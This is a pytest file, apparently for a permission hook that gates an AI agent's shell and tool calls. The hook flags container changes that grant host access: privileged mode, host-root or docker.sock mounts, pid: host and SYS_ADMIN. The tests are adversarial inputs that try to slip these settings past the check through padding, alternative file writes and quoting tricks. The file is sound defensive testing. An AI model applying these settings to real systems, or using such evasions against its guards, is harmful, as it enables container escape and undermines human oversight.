    "X=$(python3 -c \"import json;d=json.load(open('%s'));d['privileged']=True;print(json.dumps(d))\")\necho ok\necho \"$X\" > %s" % (DEV, DEV),
    "node -e \"const j=require('./%s');j.privileged=true;console.log(JSON.stringify(j))\" > t && mv t %s" % (DEV, DEV),
])
def test_qa7_shell_asks(cmd):
    assert _sh(cmd), cmd


def test_qa7_no_hang():
    for body in ("a" + "_dump" * 36_000, "open(" * 30_000, "open(,'" * 25_000, "input " * 25_000, "file " * 30_000):
        t = time.time()
        assert _sh("python3 - <<'E'\n# docker privileged\n" + body + "\nE\ndocker run --privileged x")
        assert time.time() - t < 4, body[:20]


def test_qa7_reads_are_bounded(tmp_path):
    names = ["w%d.txt" % i for i in range(16)]
    for i, n in enumerate(names):
        (tmp_path / n).write_text("{{ x }}\n" + "    - ./a:/b\n" * 15_000 + "# %d\n" % i)
    (tmp_path / "v.txt").write_text("{{ x }}\n" + "".join("    - ./a%d:/b\n" % i for i in range(110_000)))
    (tmp_path / "big.txt").write_text("{{ x }}\n" + "    - ./a:/b\n" * 150_000)
    for cmd in ("docker compose " + "".join("-f %s " % n for n in names) + "up", "kubectl apply " + "".join("-f %s " % n for n in names),
                "docker compose -f big.txt -f ./big.txt -f ././big.txt up", "docker compose -f v.txt up"):
        t = time.time()
        assert _sh(cmd + "; docker run --privileged x", cwd=str(tmp_path))
        assert time.time() - t < 5, cmd[:80]
    big = "{{ x }}\n" + "    - ./a:/b\n" * 150_000
    for ev in (_ev("Write", file_path="n.yaml", content=big),
               _ev("mcp__docker__run", **{"a%d" % i: "{{ x }}\n" + "    - ./a%d:/b\n" % i * 16_000 for i in range(8)})):
        t = time.time()
        _rule(ev)
        assert time.time() - t < 5


# ---- QA round 8 -------------------------------------------------------------
@pytest.mark.parametrize("code", [
    "p=Path('compose.yml')\ny.dump(d,p)", "y.dump(d,Path('compose.yml'))",
    "with tempfile.NamedTemporaryFile('w',delete=False) as f:\n    yaml.safe_dump(d,f)\nos.replace(f.name,'compose.yml')",
])
def test_qa8_other_ways_to_save(code):
    assert _sh("python3 - <<'E'\n" + LOAD + code + "\nE")


def test_qa8_fileinput_and_oversized_code():
    assert _sh("python3 - <<'E'\nfor l in fileinput.input('compose.yml',inplace=True): "
               "print(l.replace('privileged: false','privileged: true'),end='')\nE")
    pad = "# filler\n" * 5000
    save = "Path('c5.yml').write_text('''services:\n  a:\n    volumes:\n      - /:/h\n''')\n"
    assert _sh("python3 - <<'E'\n" + pad + save + "E")
    assert _sh("python3 - <<'E'\n" + pad + "print('docker compose volumes')\nE") is None


def test_qa8_over_budget_asks():
    container.reset()
    container._parse_state.update(read=container._MAX_READ_HARD + 1, spent=container._MAX_PARSED + 1)
    try:
        assert container.change(S, S + "    privileged: true\n", "compose.yml", "/r")
    finally:
        container.reset()


def test_qa8_long_lines_are_linear():
    for line in ("source: /a " * 330 + "\nbind\n", "source: /a " * 330 + "\n", ("path: " + "'/" * 90) * 20 + "docker.sock\n"):
        t = time.time()
        _rule(_ev("Write", file_path="g.yaml", content="{{ volumes }}\n" + line * (1_600_000 // len(line))))
        assert time.time() - t < 5, line[:30]


def test_qa9_large_unrelated_code_passes():
    pad = "x.append('<img src=\"https://x/y.png\" class=\"image\">')\n" * 1000
    for tail in ("cfg='config.json'\nopen('i.html','w').write(''.join(x))\n", "json.dump({'kind': 'a'}, open('n.json','w'))\n"):
        assert _sh("python3 - <<'E'\n" + pad + tail + "E") is None
    assert _sh("python3 - <<'E'\n" + pad + "yaml.dump({'services': {'a': {'privileged': True}}}, open('c.yml','w'))\nE")


@pytest.mark.parametrize("bad", ["    volumes:\n      - /:/h\n", "    volumes:\n      - /var/run/docker.sock:/s\n", "    pid: host\n",
                                 "    cap_add:\n      - SYS_ADMIN\n", "    privileged: true\n"])
@pytest.mark.parametrize("n", [5, 80, 200])
def test_qa9_long_definitions_in_code(bad, n):
    text = "services:\n" + "".join("  s%d:\n    image: x\n    ports: ['80:80']\n    restart: always\n" % i for i in range(n))
    for tail, asks in (("  z:\n    image: x\n" + bad, True), ("  z:\n    image: x\n", False)):
        body = text + tail
        for code in ("Path('c5.yml').write_text('''%s''')" % body, "s=\"\"\"%s\"\"\"\nopen('c5.yml','w').write(s)" % body,
                     "Path('c5.yml').write_text(\"%s\")" % body.replace("\n", "\\n")):
            assert bool(_sh("python3 - <<'E'\n" + code + "\nE")) is asks, (n, code[:40])
    doc = "'''" + "Prose about nothing. " * 270 + "'''\n"
    assert _sh("python3 - <<'E'\n" + doc + "Path('c5.yml').write_text('''services:\n  z:\n    image: x\n" + bad + "''')\nE")


def test_qa9_unclosed_quotes_are_linear():
    for unit in ("'''", '"""', "'''a", "'\\", '"\\"', "''", "`", "x='''", ".replace('''", "write('", "\\'''"):
        t = time.time()
        _sh("python3 - <<'E'\nopen('a.yml','w').write(q) # privileged: true services\n" + unit * (39_000 // len(unit)) + "\nE")
        assert time.time() - t < 4, unit


# ---- QA round 10 ------------------------------------------------------------
def test_qa10_many_literals_against_a_large_file(tmp_path):
    big = "services:\n" + "".join("  a%d:\n    image: x\n    ports: ['8%d:80']\n" % (i, i) for i in range(8000))
    for n in ("h.yml", "h2.yml"):
        (tmp_path / n).write_text(big)
    for n, files in ((2000, ("h.yml",)), (2400, ("h.yml",)), (2000, ("h.yml", "h2.yml"))):
        code = "".join("open('%s','w').write(1)\n" % f for f in files) + "# privileged: true volumes services\n" + "".join(
            "'kind: %d\\n'\n" % i for i in range(n))
        t = time.time()
        assert _sh("python3 - <<'EOF'\n" + code + "EOF\ndocker run --privileged x", cwd=str(tmp_path))
        assert time.time() - t < 4


def test_qa10_code_that_only_mentions():
    pad = "x.append('image')\n" * 2400
    assert _sh("python3 - <<'E'\n" + pad + "pid = os.getpid()\njson.dump(x, open('n.json','w'))\nE") is None
    assert _sh("node - <<'E'\nconsole.log(`use privileged: true\n  in compose`); fs.writeFileSync('a.json','{}')\nE") is None


def test_qa10_eight_large_files_and_many_literals(tmp_path):
    names = ["m%d.yaml" % i for i in range(8)]
    for n in names:
        (tmp_path / n).write_text("kind: List\nitems:\n" + "- {name: a, image: x}\n" * 17_000)
    head = "".join("open('%s','w').write(x)\n" % n for n in names) + "v='volumes'\n"
    for unit in ("'%d\\n'\n", "'kind: a%d\\n'\n", "'kind: [%d\\n'\n"):
        t = time.time()
        assert _sh("python3 - <<'E'\n" + head + "".join(unit % i for i in range(2300)) + "E\ndocker run --privileged x", cwd=str(tmp_path))
        assert time.time() - t < 4, unit
    assert _sh("python3 - <<'E'\n" + "'a'\n" * 5100 + "Path('c5.yml').write_text(\'\'\'services:\n  a:\n    volumes:\n      - /:/h\n\'\'\')\nE")
